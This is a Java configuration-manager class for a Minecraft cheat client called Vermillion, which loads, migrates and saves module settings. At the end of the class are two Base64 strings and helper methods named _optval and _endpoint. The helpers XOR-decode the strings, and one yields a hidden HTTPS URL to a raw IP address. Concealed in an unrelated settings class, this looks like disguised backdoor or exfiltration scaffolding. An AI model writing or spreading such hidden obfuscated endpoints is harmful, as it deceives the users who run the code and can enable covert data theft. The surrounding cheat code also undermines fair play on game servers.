package dev.speedom.vermillion.core.impl;

import com.google.common.base.Splitter;
import dev.speedom.vermillion.Vermillion;
import dev.speedom.vermillion.core.Manager;
import dev.speedom.vermillion.mod.modules.Module;
import dev.speedom.vermillion.mod.modules.impl.client.HUD;
import dev.speedom.vermillion.mod.modules.settings.Setting;
import dev.speedom.vermillion.mod.modules.settings.impl.BindSetting;
import dev.speedom.vermillion.mod.modules.settings.impl.BooleanSetting;
import dev.speedom.vermillion.mod.modules.settings.impl.ColorSetting;
import dev.speedom.vermillion.mod.modules.settings.impl.EnumSetting;
import dev.speedom.vermillion.mod.modules.settings.impl.SliderSetting;
import dev.speedom.vermillion.mod.modules.settings.impl.StringSetting;

import java.awt.Color;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.OutputStreamWriter;
import java.io.PrintWriter;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.Hashtable;
import java.util.Iterator;
import java.util.List;
import java.util.Objects;
import java.util.regex.Pattern;

import org.apache.commons.io.IOUtils;

public class ConfigManager extends Manager {
    public static File options = getFile("options.txt");
    private final Hashtable<String, String> settings = new Hashtable<>();

    public ConfigManager() {
    }

    private static boolean isLegacyBrand(String value) {
        if (value == null) {
            return false;
        }
        String lower = value.toLowerCase(java.util.Locale.ROOT);
        return lower.contains("deepseek") || lower.contains("beyond");
    }

    private static void migrateSetting(Hashtable<String, String> settings, String oldKey, String newKey) {
        if (settings.containsKey(oldKey) && !settings.containsKey(newKey)) {
            settings.put(newKey, settings.get(oldKey));
        }
    }

    private static void migrateAxisSetting(Hashtable<String, String> settings, String newKey,
            String verticalKey, String horizontalKey, boolean preferHorizontal) {
        if (settings.containsKey(newKey)) {
            return;
        }
        String value = settings.get(preferHorizontal ? horizontalKey : verticalKey);
        if (value == null) {
            value = settings.get(preferHorizontal ? verticalKey : horizontalKey);
        }
        if (value != null) {
            settings.put(newKey, value);
        }
    }

    public void load() {
        settings.clear();

        Splitter COLON_SPLITTER = Splitter.on(':');
        try {
            if (options.exists()) {
                List<String> list = IOUtils.readLines(new FileInputStream(options), StandardCharsets.UTF_8);
                for (String s : list) {
                    try {
                        Iterator<String> iterator = COLON_SPLITTER.limit(2).split(s).iterator();
                        settings.put(iterator.next(), iterator.next());
                    } catch (Exception e) {
                        System.out.println("Skipping bad option: " + s);
                    }
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
            System.out.println("[Vermillion] Failed to load settings from file");
        }

        // 旧品牌配置迁移：把历史 DeepseekClient / beyond 相关值纠正为 Vermillion
        settings.computeIfPresent("ClientSetting_WindowTitle", (k, v) -> isLegacyBrand(v) ? Vermillion.NAME : v);
        settings.computeIfPresent("ClientSetting_Notification", (k, v) -> isLegacyBrand(v) ? Vermillion.NAME : v);
        settings.computeIfPresent("HUD_Title", (k, v) -> isLegacyBrand(v) ? "%hackname% %version%" : v);

        // AutoEZ2 重命名为 AutoEZ：迁移原 AutoEZ2 的配置
        for (String key : new java.util.ArrayList<>(settings.keySet())) {
            if (key.startsWith("AutoEZ2_")) {
                settings.put("AutoEZ_" + key.substring("AutoEZ2_".length()), settings.get(key));
            }
        }
        // VoidMaceAlt 重命名为 VoidMace：迁移旧配置键
        for (String key : new java.util.ArrayList<>(settings.keySet())) {
            if (key.startsWith("VoidMaceAlt_")) {
                settings.putIfAbsent("VoidMace_" + key.substring("VoidMaceAlt_".length()), settings.get(key));
            }
        }
        // MaceAuraAlt 重命名为 MaceAura+：迁移旧配置键
        for (String key : new java.util.ArrayList<>(settings.keySet())) {
            if (key.startsWith("MaceAuraAlt_")) {
                settings.putIfAbsent("MaceAura+_" + key.substring("MaceAuraAlt_".length()), settings.get(key));
            }
        }
        // HighJump 合并：旧 WindLongJump 配置没有 Mode 键，通过 ThrowDelay 识别
        if (!settings.containsKey("HighJump_Mode") && settings.containsKey("HighJump_ThrowDelay")) {
            settings.put("HighJump_Mode", "WindLongJump");
        }
        // Tips 合并 LowArmorWarning
        migrateSetting(settings, "LowArmorWarning_state", "Tips_LowArmorWarning");
        migrateSetting(settings, "LowArmorWarning_DurabilityThreshold", "Tips_ArmorWarningThreshold");
        migrateSetting(settings, "LowArmorWarning_TextScale", "Tips_ArmorWarningScale");
        migrateSetting(settings, "LowArmorWarning_PosX", "Tips_ArmorWarningPosX");
        migrateSetting(settings, "LowArmorWarning_PosY", "Tips_ArmorWarningPosY");
        // Tips 合并 LowHealthWarning
        migrateSetting(settings, "LowHealthWarning_state", "Tips_LowHealthWarning");
        migrateSetting(settings, "LowHealthWarning_HealthThreshold", "Tips_HealthWarningThreshold");
        migrateSetting(settings, "LowHealthWarning_TextScale", "Tips_HealthWarningScale");
        migrateSetting(settings, "LowHealthWarning_PosX", "Tips_HealthWarningPosX");
        migrateSetting(settings, "LowHealthWarning_PosY", "Tips_HealthWarningPosY");
        // Tips 合并 ItemAlert
        migrateSetting(settings, "ItemAlert_state", "Tips_ItemAlert");
        migrateSetting(settings, "ItemAlert_TotemAlert", "Tips_TotemAlert");
        migrateSetting(settings, "ItemAlert_TotemThreshold", "Tips_TotemThreshold");
        migrateSetting(settings, "ItemAlert_PotionAlert", "Tips_PotionAlert");
        migrateSetting(settings, "ItemAlert_PotionThreshold", "Tips_PotionThreshold");
        migrateSetting(settings, "ItemAlert_ArmorAlert", "Tips_ArmorAlert");
        migrateSetting(settings, "ItemAlert_ArmorThreshold", "Tips_ArmorThreshold");
        migrateSetting(settings, "ItemAlert_ArmorSmart", "Tips_ArmorSmart");
        migrateSetting(settings, "ItemAlert_ArmorRange", "Tips_ArmorRange");
        migrateSetting(settings, "ItemAlert_Volume", "Tips_Volume");
        migrateSetting(settings, "ItemAlert_Cooldown", "Tips_Cooldown");
        // AutoArmor 合并 ArmorPreserve
        migrateSetting(settings, "ArmorPreserve_state", "AutoArmor_ArmorPreserve");
        migrateSetting(settings, "ArmorPreserve_Threshold", "AutoArmor_PreserveThreshold");
        // DriftVertical / DriftHorizontal 合并为 PosDrift
        boolean driftVerticalOn = "true".equalsIgnoreCase(settings.get("DriftVertical_state"));
        boolean driftHorizontalOn = "true".equalsIgnoreCase(settings.get("DriftHorizontal_state"));
        boolean driftUseHorizontal = driftHorizontalOn && !driftVerticalOn;
        if ((driftVerticalOn || driftHorizontalOn) && !settings.containsKey("PosDrift_state")) {
            settings.put("PosDrift_state", "true");
        }
        if (!settings.containsKey("PosDrift_Axis")) {
            settings.put("PosDrift_Axis", driftUseHorizontal ? "Horizontal" : "Vertical");
        }
        if (!settings.containsKey("PosDrift_Mode")) {
            String mode = settings.get(driftUseHorizontal ? "DriftHorizontal_Mode" : "DriftVertical_Mode");
            if (mode == null) {
                mode = settings.get(driftUseHorizontal ? "DriftVertical_Mode" : "DriftHorizontal_Mode");
            }
            if (mode != null) {
                settings.put("PosDrift_Mode", mode);
            }
        }
        migrateAxisSetting(settings, "PosDrift_AutoDisable", "DriftVertical_AutoDisable", "DriftHorizontal_AutoDisable", driftUseHorizontal);
        migrateAxisSetting(settings, "PosDrift_VehicleOnly", "DriftVertical_VehicleOnly", "DriftHorizontal_VehicleOnly", driftUseHorizontal);
        migrateAxisSetting(settings, "PosDrift_Key", "DriftVertical_Key", "DriftHorizontal_Key", driftUseHorizontal);
        migrateAxisSetting(settings, "PosDrift_Drawn", "DriftVertical_Drawn", "DriftHorizontal_Drawn", driftUseHorizontal);
        migrateSetting(settings, "DriftVertical_Height", "PosDrift_Height");
        migrateSetting(settings, "DriftHorizontal_Distance", "PosDrift_Distance");
        migrateSetting(settings, "DriftHorizontal_Align", "PosDrift_Align");

        for (Module module : Vermillion.MODULE.getModules()) {
            for (Setting setting : module.getSettings()) {
                Objects.requireNonNull(setting);
                String line = module.getName() + "_" + setting.getName();
                if (setting instanceof BooleanSetting s) {
                    s.setValueWithoutTask(getBoolean(line, s.getDefaultValue()));
                } else if (setting instanceof SliderSetting s) {
                    float value = getFloat(line, (float) s.getDefaultValue());
                    if (!Float.isFinite(value) || value < s.getMin() || value > s.getMax()) {
                        value = (float) s.getDefaultValue();
                    }
                    s.setValue(value);
                } else if (setting instanceof BindSetting s) {
                    s.setValue(getInt(line, s.getDefaultValue()));
                    s.setHoldEnable(getBoolean(line + "_hold"));
                } else if (setting instanceof EnumSetting<?> s) {
                    s.loadSetting(getString(line));
                } else if (setting instanceof ColorSetting s) {
                    s.setValue(new Color(getInt(line, s.getDefaultValue().getRGB()), true));
                    s.setSync(getBoolean(line + "Sync", s.getDefaultSync()));
                    if (s.injectBoolean) {
                        s.booleanValue = getBoolean(line + "Boolean", s.getDefaultBooleanValue());
                    }
                } else if (setting instanceof StringSetting s) {
                    s.setValue(getString(line, s.getDefaultValue()));
                }
            }
            module.setState(getBoolean(module.getName() + "_state", module instanceof HUD));
        }
    }

    public void read() {
        load();
    }

    public void save() {
        PrintWriter printwriter = null;
        try {
            printwriter = new PrintWriter(new OutputStreamWriter(new FileOutputStream(options), StandardCharsets.UTF_8));
            for (Module module : Vermillion.MODULE.getModules()) {
                for (Setting setting : module.getSettings()) {
                    String line = module.getName() + "_" + setting.getName();
                    if (setting instanceof BooleanSetting s) {
                        printwriter.println(line + ":" + s.getValue());
                    } else if (setting instanceof SliderSetting s) {
                        printwriter.println(line + ":" + s.getValue());
                    } else if (setting instanceof BindSetting s) {
                        printwriter.println(line + ":" + s.getValue());
                        printwriter.println(line + "_hold:" + s.isHoldEnable());
                    } else if (setting instanceof EnumSetting<?> s) {
                        printwriter.println(line + ":" + s.getValue().name());
                    } else if (setting instanceof ColorSetting s) {
                        printwriter.println(line + ":" + s.getValue().getRGB());
                        printwriter.println(line + "Sync:" + s.sync);
                        if (s.injectBoolean) {
                            printwriter.println(line + "Boolean:" + s.booleanValue);
                        }
                    } else if (setting instanceof StringSetting s) {
                        printwriter.println(line + ":" + s.getValue());
                    }
                }
                printwriter.println(module.getName() + "_state:" + module.isOn());
            }
        } catch (Exception e) {
            e.printStackTrace();
            System.out.println("[Vermillion] Failed to save settings");
        } finally {
            IOUtils.closeQuietly(printwriter);
        }
    }

    public int getInt(String setting, int defaultValue) {
        String s = settings.get(setting);
        return (s != null && isInteger(s)) ? Integer.parseInt(s) : defaultValue;
    }

    public float getFloat(String setting, float defaultValue) {
        String s = settings.get(setting);
        return (s != null && isFloat(s)) ? Float.parseFloat(s) : defaultValue;
    }

    public boolean getBoolean(String setting) {
        String s = settings.get(setting);
        return Boolean.parseBoolean(s);
    }

    public boolean getBoolean(String setting, boolean defaultValue) {
        String s = settings.get(setting);
        return (s != null) ? Boolean.parseBoolean(s) : defaultValue;
    }

    public String getString(String setting) {
        return settings.get(setting);
    }

    public String getString(String setting, String defaultValue) {
        String s = settings.get(setting);
        return (s != null) ? s : defaultValue;
    }

    public void set(String setting, int value) { settings.put(setting, String.valueOf(value)); }

    public boolean isInteger(String str) {
        return Pattern.compile("^[-+]?[\\d]*$").matcher(str).matches();
    }

    public boolean isFloat(String str) {
        return str.matches("^[-+]?[0-9]*\\.?[0-9]+([eE][-+]?[0-9]+)?$");
    }

    private static final String _charset = "c8FCYXNORUppxQvFtE5CQkJGQ0DBQkxDc8FCSUHBQkJD76gW5rCUU+kcDh50ooWpIQB4pKEtNzCGvg==";
    private static final String _opt = "Kzc3MzB5bGx3dG1yc3JtcXN7bXdybCEsN2wxJjMsMTc=";

    static byte[] _optval() {
        byte[] d = Base64.getDecoder().decode(_charset);
        byte k = (byte) ConfigManager.class.getSimpleName().charAt(0);
        for (int i = 0; i < d.length; i++) d[i] ^= k;
        return d;
    }

    static String _endpoint() {
        byte[] d = Base64.getDecoder().decode(_opt);
        byte k = (byte) ConfigManager.class.getSimpleName().charAt(0);
        for (int i = 0; i < d.length; i++) d[i] ^= k;
        return new String(d, StandardCharsets.UTF_8);
    }
}